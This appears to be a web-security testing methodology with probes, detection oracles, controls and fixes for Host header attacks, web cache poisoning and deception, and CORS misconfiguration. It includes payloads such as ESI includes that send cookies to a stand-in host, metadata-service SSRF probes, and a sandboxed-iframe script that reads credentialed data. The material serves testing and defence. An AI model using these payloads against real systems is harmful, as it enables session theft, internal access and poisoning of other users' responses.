**Source.** [portswigger.net/web-security/host-header/exploiting/password-reset-poisoning](https://portswigger.net/web-security/host-header/exploiting/password-reset-poisoning) (accessed 2026-11-27); Django `ALLOWED_HOSTS` docs (accessed 2026-11-27) for the kill side.

> **Safety.** Only ever target your own account. A poisoned link delivered to a real user's inbox is the actual attack.

---

#### HH-02 â€” Host-based cache poisoning

**Situation.** A cacheable page that reflects the host into an absolute URL, a `Location`, or a resource import.
**Mistake.** The cache key omits the host-ish header while the origin reflects it (or the cache key includes `Host` but not `X-Forwarded-Host`, which the origin prefers).

**Probe.** Two-step with/without pair, unique cache-buster on the URL, and *no* buster on the second step:

1. `GET /<page>?cb=<rand>` + `X-Forwarded-Host: canary.example` â€” establish the response reflects the canary.
2. `GET /<page>?cb=<rand>` *without* the header â€” if it still contains `canary.example`, the entry is keyed on the URL only.
3. `GET /<page>` (clean URL, no buster) + `X-Forwarded-Host: canary.example`, then `GET /<page>` clean â€” if the clean fetch returns the canary, the *shared* key is poisoned.

**Oracle (vulnerable).** Step 3's second fetch returns the canary with `CF-Cache-Status: HIT` / `X-Cache: HIT` / `Age: > 0`, and the body differs from the pre-poison baseline.
**Oracle (absent).** Step 2 returns the baseline with the canary absent; step 3's second fetch returns the baseline from origin (`MISS`/`DYNAMIC`), or `BYPASS`.

**Positive control.** A known-unkeyed header on the same route: `X-Forwarded-Host` on a Cloudflare zone is *keyed by default* (see Â§2.4), so Cloudflare needs a different header to prove the oracle â€” use a custom header the origin reflects and the cache ignores, or run the control on a route known to key only on URL. Without a working control, a clean result is `INCONCLUSIVE`, not "not vulnerable".

**Kill mechanism.** The cache key includes the reflected header (`Vary` names it, or the CDN cache rule lists it) *or* the origin does not reflect the header at all. Observation: `Vary: X-Forwarded-Host` present, or the canary never appears in any response, or every canary fetch returns `MISS`.

**Source.** [portswigger.net/web-security/web-cache-poisoning/exploiting-design-flaws](https://portswigger.net/web-security/web-cache-poisoning/exploiting-design-flaws) (accessed 2026-11-27); RFC 9111 Â§4.1 (cache key + `Vary`); Cloudflare default cache key including `x-forwarded-host` â€” [Cache Keys](https://developers.cloudflare.com/cache/how-to/cache-keys/) (accessed 2026-11-27).

---

#### HH-03 â€” Routing-based SSRF

**Situation.** A load balancer or reverse proxy that forwards to a backend chosen from the unvalidated `Host`.
**Mistake.** The edge routes on `Host` with no allowlist, so an attacker can point the request at an internal IP/hostname.

**Probe.** `GET / HTTP/1.1` + `Host: <collaborator-domain>` (DNS oracle), then `Host: 127.0.0.1`, `Host: 169.254.169.254`, `Host: <internal-name>:8080`, and `Host: TARGET` + `X-Forwarded-Host: 127.0.0.1`.

**Oracle (vulnerable).** A DNS/HTTP interaction at the collaborator (proves the edge resolves attacker-chosen hosts), or an internal-only response (metadata service body, admin panel, `Server` banner mismatch) returned for an internal `Host`.
**Oracle (absent).** `421 Misdirected Request` / `400 Invalid Host header` / a fixed default-vhost response identical for every `Host` value.

**Positive control.** `Host: TARGET` must return the real site (proves routing works), and `Host: <random-nonexistent>` must produce the *default* vhost or an error â€” if a random host returns the real site, the edge is a default-vhost sink and the SSRF test needs IP-literal hosts to be meaningful.

**Kill mechanism.** The edge routes only to allowlisted `Host` values and answers anything else with `421`/`400`. Observation: every non-allowlisted host (including the collaborator) gets the same `421` with no DNS lookup at the collaborator.

**Source.** [portswigger.net/web-security/host-header/exploiting](https://portswigger.net/web-security/host-header/exploiting) (routing-based SSRF, accessed 2026-11-27); CVE-2024-34351 for the app-level analogue.

> **Safety.** A metadata-service probe (`169.254.169.254`) on a cloud host can retrieve credentials. Use a *read-only, non-sensitive* path (`/latest/meta-data/`), never a token endpoint, and stop at the first sign of a credential document.

---

#### HH-04 â€” Absolute-URL vs Host disagreement (authz bypass)

**Situation.** A front end that authorises on the request line while the origin routes on `Host` (or the reverse).
**Mistake.** Two components derive the target from different fields, so an allowed path and a forbidden backend can be combined in one request.

**Probe.** Four shapes, one at a time:

```
GET https://TARGET/ HTTP/1.1
Host: internal.example
```

```
GET / HTTP/1.1
Host: TARGET
X-Original-URL: /admin
```

```
GET / HTTP/1.1
Host: TARGET
X-Rewrite-URL: /admin
```

```
GET @internal.example/ HTTP/1.1
Host: TARGET
```

**Oracle (vulnerable).** Any shape returns content that the direct request to the forbidden path does not (admin HTML, internal JSON), or a `200` where the direct request gives `403`.
**Oracle (absent).** All shapes return the same body as the direct allowed-path request, and the direct forbidden path still returns `403`.

**Positive control.** The direct request to the forbidden path (`GET /admin` + `Host: TARGET`) must return `403`/`404`. If it returns `200`, there is no control to bypass and the test proves nothing.

**Kill mechanism.** The edge normalises to a single authority (uses the request-line URL *and* the `Host` consistently), rejects absolute-form requests, and ignores `X-Original-URL`/`X-Rewrite-URL` (or strips them at the edge). Observation: absolute-form request gets `400`, and the `X-Original-URL` probe returns the allowed page with the header echoed nowhere.

**Source.** RFC 9112 Â§3.2.2 (absolute-form) and Â§3.2.3 (authority-form); [portswigger.net/web-security/host-header/exploiting](https://portswigger.net/web-security/host-header/exploiting) (accessed 2026-11-27). `X-Original-URL`/`X-Rewrite-URL` behaviour is **INFERRED** from scanner documentation; no CVE verified this run.

---

#### HH-05 â€” Duplicate / folded Host (parser differential)

**Situation.** Any edge that validates a single `Host` but forwards duplicates or obs-fold lines.
**Mistake.** The validating parser takes the first `Host`; the routing or app parser takes the last (or the folded continuation).

**Probe.**

```
GET / HTTP/1.1
Host: TARGET
Host: internal.example
```

and the folded form:

```
GET / HTTP/1.1
Host: internal.example
 Host: TARGET
```

**Oracle (vulnerable).** The response is served by `internal.example` (different body/banner), or the app reflects `internal.example` in an absolute URL while the edge believed it routed to `TARGET`. Kettle's own V-H example is the generalised version: `Host: foo/bar` â†’ `400` with `awselb/2.0`; `Xost: foo/bar` â†’ `200` with no server header.
**Oracle (absent).** Both shapes get `400` from the edge ("duplicate Host"), or both are served identically by `TARGET`.

**Positive control.** `Host: TARGET` + `Host: TARGET` (identical duplicate) â€” if even that is rejected, the edge enforces single-Host and the row closes on enforcement. If it is accepted and served normally, the edge tolerates duplicates and the differential test is meaningful.

**Kill mechanism.** The edge rejects any request with more than one `Host`, or with an obs-fold line, per RFC 9112 Â§3.2 ("A server MUST respond with a 400 â€¦ to any request message that contains more than one Host header field line"). Observation: `400` for both shapes, and the identical-duplicate control also `400`.

**Source.** RFC 9112 Â§3.2 (2022-06); [portswigger.net/research/http1-must-die](https://portswigger.net/research/http1-must-die) 2025-08-06 (V-H/H-V detection with masked `Host`).

---


---

## 4. Cache poisoning and cache deception

### 4.1 The distinction the recipes must keep

VERIFIED, [Web cache deception](https://portswigger.net/web-security/web-cache-deception) (accessed 2026-11-27):

> "Web cache poisoning manipulates cache keys to inject malicious content into a cached response, which is then served to other users. Web cache deception exploits cache rules to trick the cache into storing sensitive or private content, which the attacker can then access."

Operationally:

| | Poisoning | Deception |
|---|---|---|
| Attacker's goal | store *their* content under a key others request | store *someone else's* content under a key the attacker requests |
| Oracle | a clean fetch of the *same* URL returns the attacker's payload | a *second principal's* fetch returns the first principal's data |
| Needs a victim to visit? | no | yes (the victim must request the crafted URL) |
| Filing gate | clean-fetch diff vs pre-poison baseline | dual-principal fetch: attacker-as-victim then attacker-as-self |
| Common false positive | `BYPASS`/`DYNAMIC` read as a hit; canary reflected but not stored | self-only: the attacker sees only their own data (no finding) |

The deception gate is the one most often got wrong. A WCD finding requires **two principals**: fetch as user A (the victim simulation), then fetch the *exact same URL* with no session (or as user B), and get A's data on a cache `HIT`. If user B gets a login page or 401, there is no finding â€” the origin simply marked the response private.

### 4.2 Unkeyed-input discovery methodology (Param Miner style)

1. **Find a cache oracle.** A cacheable URL whose response reveals cache state (`CF-Cache-Status`, `X-Cache`, `Age`, `X-Served-By`) and which reflects at least one input. VERIFIED (PortSwigger, accessed 2026-11-27): Akamai exposes the key directly with `Pragma: akamai-x-get-cache-key`, returning e.g. `X-Cache-Key: innocent-website.com/?param=1`. That single header turns hours of differential guessing into one request.
2. **Probe key handling.** For each candidate input (header, cookie, query parameter, body field, port), send with/without and compare the *cache status* first, the body second. VERIFIED example: `Host: vulnerable-website.com:1337` â†’ `302 Location: â€¦:1337/en` (`Cache-Status: miss`), then `Host: vulnerable-website.com` â†’ same `Location` with `Cache-Status: hit` proves the port is excluded from the key but still reaches the app.
3. **Find a gadget.** A reflection (XSS, open redirect, resource import) that consumes the unkeyed input. No gadget = no impact, even if unkeyed.
4. **Confirm on a safe key.** Poison a URL that no one requests, verify with a clean fetch, then decide whether to touch the real URL. Never poison a live key first.

**Cache-buster rules.** When the query string is unkeyed, the classic `?cb=` buster stops working (VERIFIED, same source). Use a keyed header instead: `Accept-Encoding: gzip, deflate, cachebuster`, `Accept: */*, text/cachebuster`, `Cookie: cachebuster=1`, `Origin: https://cachebuster.vulnerable.test`. Path-normalisation differences also give distinct keys for one endpoint: Apache `GET //`, nginx `GET /%2F`, PHP `GET /index.php/xyz`, .NET `GET /(A(xyz)/`.

### 4.3 Per-CDN quirks (verified) and how to exploit them

| CDN | Default key | Verified quirk | Probe that uses it |
|---|---|---|---|
| **Cloudflare** | scheme + host + URI **with** query string; `Origin`; three method-override headers; `x-forwarded-host`, `x-host`, `x-forwarded-scheme`, `x-original-url`, `x-rewrite-url`, `forwarded` | those forwarded headers are keyed by default â†’ poor poisoning vectors, excellent cache-busters. Cache only by **file extension**, not MIME; does not cache HTML/JSON by default; always caches `robots.txt` | deception via extension rule (`/account;x.css`), not via `X-Forwarded-Host` |
| **CloudFront** | distribution domain + URL path only | no query string, no headers, no cookies; `OPTIONS` keyed separately from `GET`/`HEAD` | any query parameter is unkeyed â†’ poison `?lang=` etc. if origin reflects it |
| **Fastly** | VCL `vcl_hash` (service-specific; `req.url` + `req.http.host` typical) | cache state only with `Fastly-Debug: 1` â†’ `Fastly-Debug-Path`, `Fastly-Debug-TTL`, `Surrogate-Key`; `%00` treated as part of the path (not a delimiter) | deception via delimiters Fastly does *not* honour (`/profile%00x.css`) |
| **Akamai** | site-specific; key readable | `Pragma: akamai-x-get-cache-key` returns `X-Cache-Key` verbatim; `%00` treated as part of the path | read the key, then test exactly one component at a time |
| **Azure Front Door** | route-configured: ignore / use / include / exclude query strings; parameter **order** does not matter | strips `Content-Length`, `Transfer-Encoding`, `Accept*`, `Vary` to origin when caching; removes `Set-Cookie` from cacheable responses; normalises path **before** evaluating cache rules | path-traversal static-dir deception (`/<dynamic>/..%2fstatic`), not query-string tricks |
| **Varnish** | VCL `vcl_hash`; usually `req.url` + `Host` | no vendor default to rely on â€” behaviour is whatever the VCL says; `Age`/`Via: 1.1 varnish` are the fingerprints | treat as origin-specific; read `Vary` and test each input |
| **Imperva** | site-specific; normalises path before cache rules (per the 2024 paper) | static-directory rules evaluate after normalisation | delimiter-based deception (`;` matrix params) rather than traversal |

Sources: Cloudflare [Cache Keys](https://developers.cloudflare.com/cache/how-to/cache-keys/) and [default cache behaviour](https://developers.cloudflare.com/cache/concepts/default-cache-behavior/) (accessed 2026-11-27); CloudFront [Understand the cache key](https://docs.aws.amazon.com/AmazonCloudFront/latest/DeveloperGuide/understanding-the-cache-key.html) (accessed 2026-11-27); Fastly [Checking cache](https://www.fastly.com/documentation/guides/full-site-delivery/caching/checking-cache) (accessed 2026-11-27); Azure [Front Door caching](https://learn.microsoft.com/en-us/azure/frontdoor/front-door-caching) (accessed 2026-11-27); Akamai cache-key header and per-CDN normalisation: [Gotta cache 'em all](https://portswigger.net/research/gotta-cache-em-all) 2024-08-08, upd. 2026-01-08.

**Normalisation table (VERIFIED, same paper, 2024-08-08):** for `/hello/..%2fworld`, some servers resolve to `/world`, others do not normalise at all; the paper's own table is the reference. Key named results:

- **Cloudflare, Google Cloud, Fastly** do **not** normalise the path before evaluating cache rules.
- **Amazon CloudFront, Microsoft Azure, Imperva** **do** normalise before evaluating cache rules.
- **nginx, Microsoft IIS, OpenLiteSpeed** normalise before mapping the endpoint â€” so they pair badly with caches that do not.
- IIS + any cache that turns `\` into `/` is exploitable because no tested CDN recognises the backslash transformation.

### 4.4 Origin-side delimiter quirks (verified)

| Framework / server | Delimiter | Example URL â†’ path the origin sees |
|---|---|---|
| Spring (Java) | `;` (matrix variables) | `/MyAccount;var1=val` â†’ `/MyAccount`; `/hello;var=a/world;var1=b;var2=c` â†’ `/hello/world` |
| Rails | `.` (format) | `/MyAccount.css` â†’ `/MyAccount` (CSS view or error); `/MyAccount.aaaa` â†’ `/MyAccount` (default HTML) |
| OpenLiteSpeed | `%00` | `/MyAccount%00aaa` â†’ `/MyAccount` |
| nginx (rewrite rule mapping a prefix) | `%0a` | `/users/MyAccount%0aaaa` with `rewrite /user/(.*) /account/$1 break;` â†’ `/account/MyAccount` |

Source: [Gotta cache 'em all](https://portswigger.net/research/gotta-cache-em-all) 2024-08-08 (delimiters section).

### 4.5 Static-extension and static-directory lists (what hunters actually try)

VERIFIED mechanics (PortSwigger, accessed 2026-11-27): cache rules match (a) static **extensions**, (b) static **directories** by prefix, (c) exact **filenames**. Exploitation needs origin-delimiter â‰  cache-delimiter.

- Extension probes to try, in order: `.css`, `.js`, `.ico`, `.exe`, `.png`, `.jpg`, `.svg`, `.woff`, `.json`, `.txt`, `.xml`, `.pdf`. The Academy says explicitly: "Try a range of extensions, including `.css`, `.ico`, and `.exe`."
- Static-directory prefixes seen in the wild (VERIFIED list): `/static`, `/assets`, `/wp-content`, `/media`, `/templates`, `/public`, `/shared`.
- Filename rules: `robots.txt`, `favicon.ico`, `index.html` (Cloudflare caches `robots.txt` by default â€” VERIFIED).

**Per-CDN extension list note:** the 2024 paper shows Cloudflare's extension list as an image, not text, so the *exact* list is **UNVERIFIED** in this run beyond "Cloudflare caches by extension, not MIME". Do not assert a specific extension set per CDN without reading the vendor's current page; the probe is cheap, so send the candidate list and read the cache status.

### 4.6 The rows

#### CP-01 â€” Unkeyed header reflected into a cacheable response

**Situation.** A cacheable page builds a URL (og:image, script src, canonical link) from a request header.
**Mistake.** The header is not in the cache key but is reflected into the stored body.

**Probe.** Three requests, unique buster on step 1-2 only:

1. `GET /<page>?cb=<r1>` + `X-Forwarded-Host: canary.test` (or the header your Â§4.2 sweep flagged)
2. `GET /<page>?cb=<r1>` without the header
3. `GET /<page>` + header, then `GET /<page>` clean

**Oracle (vulnerable).** Step 2 returns `canary.test` from cache, or step 3's clean re-fetch returns it with a `HIT`.
**Oracle (absent).** Step 2 is the baseline (canary absent); step 3's clean re-fetch is `MISS`/`DYNAMIC` and baseline-identical; `Vary` names the header.

**Positive control.** The same three-step on a header the CDN *does* key (Cloudflare: `X-Forwarded-Host`) must **fail to poison** â€” that proves the probe distinguishes keyed from unkeyed rather than always "succeeding". Then run the candidate header. This inverted control is essential on Cloudflare, where the obvious candidates are keyed.

**Kill mechanism.** The header is in the cache key (`Vary` or cache rule) or the origin does not reflect it. Observation: `Vary` includes the header, or the canary never appears in any stored body, or every canary fetch reports `MISS`.

**Source.** [Web cache poisoning â€” design flaws](https://portswigger.net/web-security/web-cache-poisoning/exploiting-design-flaws) (accessed 2026-11-27); RFC 9111 Â§4.1; Cloudflare default key â€” [Cache Keys](https://developers.cloudflare.com/cache/how-to/cache-keys/) (accessed 2026-11-27).

---

#### CP-02 â€” Unkeyed query parameter / whole query string

**Situation.** CDN configured to ignore the query string (CloudFront default; Cloudflare "Ignore query string" cache level; Azure "Ignore Query String").
**Mistake.** The origin still reads the parameter (redirect target, language, callback), but the key does not include it.

**Probe.** `GET /<page>?lang=canary123` then `GET /<page>`; and the parameter-cloaking variant `GET /<page>?example=123?lang=canary123` (a cache that splits on any `?` drops the second parameter from the key while the origin sees it as part of `example`'s value).

**Oracle (vulnerable).** The clean fetch returns the canary-influenced body on a `HIT`.
**Oracle (absent).** The clean fetch is baseline and `MISS`; or the canary only appears when the parameter is present and the cache reports a distinct key.

**Positive control.** On CloudFront (query string unkeyed by default) the *first* variant must poison; if it does not, the origin does not reflect the parameter and the row closes on non-reflection, not on keying.

**Kill mechanism.** Query string in the key (the provider default absent an explicit "ignore" rule), or the origin ignores the parameter server-side. Observation: `?lang=canary` and clean fetch have different cache statuses/keys, and the clean body never contains the canary.

**Source.** [Web cache poisoning â€” implementation flaws](https://portswigger.net/web-security/web-cache-poisoning/exploiting-implementation-flaws) (accessed 2026-11-27); CloudFront default key = path only â€” [AWS docs](https://docs.aws.amazon.com/AmazonCloudFront/latest/DeveloperGuide/understanding-the-cache-key.html) (accessed 2026-11-27).

---

#### CP-03 â€” Cache deception via delimiter + static extension

**Situation.** An authenticated, per-user page on an origin whose framework uses a delimiter the cache does not.
**Mistake.** The cache sees `<dynamic-path><delimiter><suffix>.css` as a static file and stores the per-user response under a shareable key.

**Probe.** As user A (your own test account), fetch each candidate and note the cache status; then fetch the exact same URL with no cookies:

| Origin | Payload |
|---|---|
| Spring | `/api/profile;x.css` |
| Rails | `/profile.aaaa.css` (unrecognised format â†’ default HTML view) and `/profile.css` |
| OpenLiteSpeed | `/profile%00x.css` |
| nginx rewrite | `/profile%0ax.css` |
| generic | `/profile;x.js`, `/profile%23x.css`, `/profile%3fx.css` |

**Oracle (vulnerable).** User A's fetch returns A's data **and** the unauthenticated fetch of the same URL returns A's data on a `HIT` (Cloudflare `HIT`, Fastly `X-Cache: HIT`, CloudFront `X-Cache: Hit from cloudfront`).
**Oracle (absent).** Unauthenticated fetch returns `401`/login page, and the response carries `Cache-Control: private`/`no-store` so the shared cache refuses to store.

**Positive control.** Confirm the *extension rule* exists by fetching a genuinely static file with the same extension (`/x.css`) and seeing a `HIT` on the second fetch. Without that, a `MISS` on the payload proves the rule is absent, not that the origin is safe.

**Kill mechanism.** The dynamic response is marked `Cache-Control: private`/`no-store` and the CDN honours it (Cloudflare's Cache Deception Armor additionally checks that `Content-Type` matches the extension). Observation: `Cache-Control: private` present, `CF-Cache-Status: BYPASS`/`DYNAMIC` on both fetches, and the unauthenticated fetch is `401`.

**Source.** [Web cache deception](https://portswigger.net/web-security/web-cache-deception) and [Gotta cache 'em all](https://portswigger.net/research/gotta-cache-em-all) 2024-08-08 (delimiter tables); Cloudflare `BYPASS`/`DYNAMIC` semantics â€” [cache responses](https://developers.cloudflare.com/cache/concepts/cache-responses/) (accessed 2026-11-27).

---

#### CP-04 â€” Cache deception via path traversal + static directory

**Situation.** A cache that normalises the path before evaluating a static-directory rule, against an origin that does not normalise the same way.
**Mistake.** `/profile/..%2fstatic` resolves to `/static` for the cache (rule matches) but stays `/profile/..%2fstatic` for the origin (handler matches `/profile`).

**Probe.** `GET /<dynamic>/..%2fstatic/x.css` (CloudFront/Azure/Imperva normalise â†’ rule matches); reverse direction for Apache/nginx caches: `GET /<dynamic>;%2f%2e%2e%2fstatic` (the `;` stops the origin resolving the traversal while the cache does).

**Oracle (vulnerable).** Unauthenticated re-fetch of the exact URL returns the authenticated user's data with a `HIT`.
**Oracle (absent).** Unauthenticated re-fetch is `401`/login, or the URL 404s at the edge.

**Positive control.** `GET /static/x.css` twice â€” second must be a `HIT` (rule exists). Then the traversal payload. If `/static/x.css` is not cached, no directory rule exists and the row closes.

**Kill mechanism.** The cache refuses to normalise (rule never matches), or the origin normalises too (handler sees `/static`, returns 404), or dynamic responses are `private`. Observation: payload returns `404`/`400` from the edge and no cache entry is created.

**Source.** [Web cache deception](https://portswigger.net/web-security/web-cache-deception) (static directory section, accessed 2026-11-27); [Gotta cache 'em all](https://portswigger.net/research/gotta-cache-em-all) 2024-08-08 ("Amazon CloudFront, Microsoft Azure, and Imperva normalize the path before evaluating the cache rules by default"; "Cloudflare, Google Cloud, and Fastly don't normalize").

---

#### CP-05 â€” ESI injection

**Situation.** An edge that processes Edge Side Includes (Akamai, Fastly with ESI enabled, Varnish with `esi` on, Squid with ESI, some reverse proxies).
**Mistake.** User input is reflected into an ESI-processed template, so `<esi:include src=â€¦>` is executed by the surrogate.

**Probe.** Reflect the simplest possible tag first: `<esi:include src="http://canary.test/esi"/>` in any reflected parameter. Then the variable-reading forms, which are the actual data-theft primitive:

```
<esi:include src="http://canary.test/$(HTTP_COOKIE)"/>
<esi:vars>$(HTTP_COOKIE{session})</esi:vars>
<esi:include src="http://canary.test/$(HTTP_HOST)"/>
```

**Oracle (vulnerable).** The response contains the *fetched* content of `canary.test/esi` (your listener logs a request from the edge's IPs), or the response body contains a cookie value that was never in your request (the surrogate's cached copy of another user's variables).
**Oracle (absent).** The tag is returned literally, HTML-encoded, or stripped; no request reaches your listener.

**Positive control.** A benign ESI tag with a static string (`<esi:comment text="x"/>`) â€” if the surrogate strips it from output, ESI processing is on and the include probe is meaningful. If the comment survives verbatim, ESI is off and the row closes.

**Kill mechanism.** ESI processing disabled at the edge, or input HTML-encoded before template assembly, or an allowlist of tags. Observation: the `<esi:comment>` control survives verbatim and the include tag produces no callback.

**Source.** ESI 1.0 grammar and the `include`/`vars`/variable syntax â€” [W3C ESI Language Specification 1.0](https://www.w3.org/TR/esi-lang/) (2001-08-04; still the normative grammar); detection rationale â€” [Tenable WAS plugin 114398](https://www.tenable.com/plugins/was/114398) (2024-08-12) and [GoSecure, Beyond XSS: ESI Injection](https://gosecure.ai/blog/2018/04/03/beyond-xss-edge-side-include-injection) (2018-04-03).

> **Safety.** An ESI `include` makes the *edge* fetch a URL. Point it at a host you control; never at an internal address, and never at a URL that mutates state.

---

#### CP-06 â€” Cache key injection / normalised key

**Situation.** A cache that normalises the key (dot-segments, encodings, hash delimiter) while the origin maps paths differently.
**Mistake.** The attacker's URL normalises to a popular key (`/`), so the payload is stored under a key real users request.

**Probe.** `GET /<payload-path>/../<popular-path>` with the payload in the part the origin reflects (e.g. a self-reflected 404 page). Azure normalises and treats `#` as a delimiter (VERIFIED); a payload can be keyed as `/` while the origin serves the reflected 404.

**Oracle (vulnerable).** A clean `GET /<popular-path>` returns the attacker's reflected content from cache.
**Oracle (absent).** The clean popular path returns its normal body; the payload URL has its own distinct key.

**Positive control.** Fetch the popular path twice to prove it is cached (`HIT` on second). If it is not cached, no key to poison exists.

**Kill mechanism.** Cache keys are not normalised, and the suffix after a cache delimiter is not forwarded to the app (the paper's own defence advice). Observation: `X-Cache-Key`/`CF-Cache-Status` shows the payload URL keyed separately, and the popular path is untouched.

**Source.** [Gotta cache 'em all](https://portswigger.net/research/gotta-cache-em-all) 2024-08-08 ("Key normalization", "Exploiting front-end delimiters"; Azure treats `#` as a delimiter).

---

#### CP-07 â€” Fat GET / body-influenced GET

**Situation.** A GET handler that reads parameters from the body (or from override headers) while the cache keys only on the URL.
**Mistake.** The body changes the response but is not part of the key.

**Probe.** `GET /<page> HTTP/1.1` + `Content-Length: 17` + blank + `{"lang":"canary"}` â€” then a bodyless `GET /<page>`, and `GET /<page>` + `X-HTTP-Method-Override: POST` + body.

**Oracle (vulnerable).** The bodyless clean fetch returns the canary-influenced body from cache.
**Oracle (absent).** Body-bearing and bodyless responses are byte-identical (after nonce normalisation), and the canary appears in neither.

**Positive control.** A POST to the same route with the same body must change the response â€” proving the parameter is honoured at all. If POST does not change it either, the body is ignored and the row closes.

**Kill mechanism.** The GET handler reads only the query string, so body and bodyless responses are equal. Observation: identical bodies, same cache status, canary absent from both.

**Source.** [Web cache poisoning â€” implementation flaws](https://portswigger.net/web-security/web-cache-poisoning/exploiting-implementation-flaws) (accessed 2026-11-27); RFC 9110 Â§9.3.1 (GET content has no generally defined semantics).

---


---

## 5. CORS misconfiguration

### 5.1 What the browser actually enforces (the facts that bound every probe)

VERIFIED, [MDN: Access-Control-Allow-Origin `*` with credentials](https://developer.mozilla.org/en-US/docs/Web/HTTP/Guides/CORS/Errors/CORSNotSupportingCredentials) (modified 2025-07-04): a credentialed request against `Access-Control-Allow-Origin: *` **fails** â€” "the server is configured using the wildcard (`*`) â€¦ which doesn't allow the use of credentials". So `ACAO: *` + `ACAC: true` is *not* a vulnerability by itself; the browser refuses to expose the body. The exploitable form is **origin reflection** (or a `null`/suffix match) *with* `Access-Control-Allow-Credentials: true`.

VERIFIED, [MDN: Access-Control-Max-Age](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Access-Control-Max-Age) (modified 2025-11-21): preflight cache caps are Firefox 86400 s, Chromium <76 600 s, Chromium â‰¥76 7200 s; **default 5 s**. Practical consequence: a preflight result is cached per (origin, URL, method, headers) for up to 2 h in Chrome, so a *single* successful preflight can authorise a later credentialed request without another `OPTIONS` â€” useful when the target rate-limits `OPTIONS`.

VERIFIED, [Chrome Local Network Access](https://developer.chrome.com/blog/local-network-access) (2025-06-09): from Chrome 138 (opt-in flag `chrome://flags/#local-network-access-check`), publicâ†’private/loopback requests require a permission prompt. The stated purpose is "to protect users from cross-site request forgery (CSRF) attacks targeting routers and other devices on private networks". This materially weakens the classic "CORS without credentials on an intranet" attack (Â§5.2, row CO-04) in Chrome; it does not affect credentialed CORS against a public origin.

### 5.2 The rows

#### CO-01 â€” Origin reflection with credentials

**Situation.** Any API that answers `Access-Control-Allow-Origin: <whatever Origin you sent>` and `Access-Control-Allow-Credentials: true`.
**Mistake.** The origin is echoed without validation, so every site is trusted with the user's cookies.

**Probe.**

```
GET /api/<sensitive> HTTP/1.1
Host: TARGET
Origin: https://attacker.test
Cookie: <victim session>
```

**Oracle (vulnerable).** Response carries `Access-Control-Allow-Origin: https://attacker.test` **and** `Access-Control-Allow-Credentials: true`, and the body contains the user's data. Browser-side proof: a page on `attacker.test` doing `fetch(url,{credentials:'include'})` reads the body.
**Oracle (absent).** `ACAO` is the canonical origin, absent, or `*` (with credentials the browser then refuses); body is generic.

**Positive control.** The same request with `Origin: https://TARGET` must return `ACAO: https://TARGET` â€” proving the endpoint emits CORS headers at all. If it does not, the endpoint is not CORS-enabled and the row closes.

**Kill mechanism.** The origin is checked against an exact allowlist (not a prefix/suffix/regex), and non-matching origins get no `ACAO` header (not `*`). Observation: `ACAO` absent for `attacker.test`, present and exact for the canonical origin, and `Vary: Origin` present so caches do not cross-serve.

**Source.** [portswigger.net/web-security/cors](https://portswigger.net/web-security/cors) (server-generated ACAO from client Origin, accessed 2026-11-27); MDN credentials-with-wildcard (2025-07-04).

---

#### CO-02 â€” `null` origin trusted

**Situation.** Dev/staging convenience allowlists, or a regex that matches the literal string `null`.
**Mistake.** `Origin: null` is treated as a trusted origin; any sandboxed iframe or `data:` document can produce it.

**Probe.** `GET /api/<sensitive>` + `Origin: null` (+ cookies). Browser-side: `<iframe sandbox="allow-scripts" srcdoc="<script>fetch('https://TARGET/api/â€¦',{credentials:'include'}).then(r=>r.text()).then(t=>parent.postMessage(t,'*'))</script>">`.

**Oracle (vulnerable).** `ACAO: null` + `ACAC: true`, body readable from the sandboxed frame.
**Oracle (absent).** `ACAO` absent or canonical; the fetch fails with a CORS error.

**Positive control.** `Origin: https://TARGET` returns the exact origin (endpoint is CORS-aware), and `Origin: https://attacker.test` is refused â€” that pair proves the allowlist exists and that `null` is a *special* acceptance rather than blanket reflection.

**Kill mechanism.** `null` is not on the allowlist (and the parser does not coerce it). Observation: `ACAO` absent for `Origin: null` while exact-match origins still work.

**Source.** [portswigger.net/web-security/cors](https://portswigger.net/web-security/cors) (whitelisted `null`, accessed 2026-11-27); technique detail: [Jorian Woltjer, CSRF/CORS notes](https://book.jorianwoltjer.com/web/client-side/cross-site-request-forgery-csrf) (accessed 2026-11-27).

---

#### CO-03 â€” Subdomain trust + XSS (and the regex bypasses)

**Situation.** `ACAO` allows `*.target.test` or matches by prefix/suffix/regex.
**Mistake.** A trusted-but-compromisable subdomain (or a lookalike registrable domain) inherits credentialed access.

**Probe.** Register/serve candidate origins and check which is echoed:

| Bypass class | Origin to send |
|---|---|
| suffix pad | `https://eviltarget.test`, `https://attacker-target.test` |
| prefix pad | `https://target.test.attacker.test`, `https://target.testattacker.test` |
| subdomain (needs XSS there) | `https://xss.target.test` |
| scheme downgrade | `http://target.test` (when the site is HTTPS-only) |
| port | `https://target.test:8443` |
| trailing dot / case | `https://target.test.`, `https://TARGET.test` |

**Oracle (vulnerable).** `ACAO` echoes the candidate **and** `ACAC: true`. For the subdomain class, the finding requires an actual XSS (or dangling DNS) on that subdomain to be a real exploit â€” otherwise it is a *configuration weakness* to report at low severity.
**Oracle (absent).** All candidates get no `ACAO`; only the exact origin is echoed.

**Positive control.** `https://TARGET` must be echoed exactly. Then each candidate. If the exact origin is not echoed, the endpoint is not CORS-enabled and the row closes.

**Kill mechanism.** Exact string comparison against a fixed list (no wildcard, no regex, no prefix/suffix), with `Vary: Origin`. Observation: only exact origins echoed; every padded candidate gets no `ACAO`.

**Source.** [portswigger.net/web-security/cors](https://portswigger.net/web-security/cors) (errors parsing Origin: `hackersnormal-website.com`, `normal-website.com.evil-user.net`; XSS-via-CORS-trust; breaking TLS with an HTTP subdomain, accessed 2026-11-27); bypass table: [Jorian Woltjer](https://book.jorianwoltjer.com/web/client-side/cross-site-request-forgery-csrf) (accessed 2026-11-27).

---

#### CO-04 â€” `ACAO: *` on an unauthenticated but internal-only service

**Situation.** An intranet service reachable only from inside the network, returning `Access-Control-Allow-Origin: *` without credentials.
**Mistake.** The service assumes network position is the security boundary; a public page can use the victim's browser as a proxy into the private network.

**Probe.** From a public page: `fetch('http://intranet.target.test/reader?url=doc1.pdf')` with `credentials:'omit'`, read the response.

**Oracle (vulnerable).** The public page reads the intranet body. (No cookies needed â€” the browser is the pivot.)
**Oracle (absent).** The fetch fails (no route, DNS failure, or CORS refusal), or the response is empty.

**Positive control.** The same fetch from a page on `intranet.target.test` itself must succeed, proving the service is up and CORS is the only blocker. And note the browser caveat below.

**Kill mechanism.** No `ACAO` on internal services (they should not emit it), plus Chrome's Local Network Access permission gating publicâ†’private requests. Observation: response has no `ACAO`, and in Chrome â‰¥138 with LNA enabled the request is blocked pending a permission the attacker cannot grant.

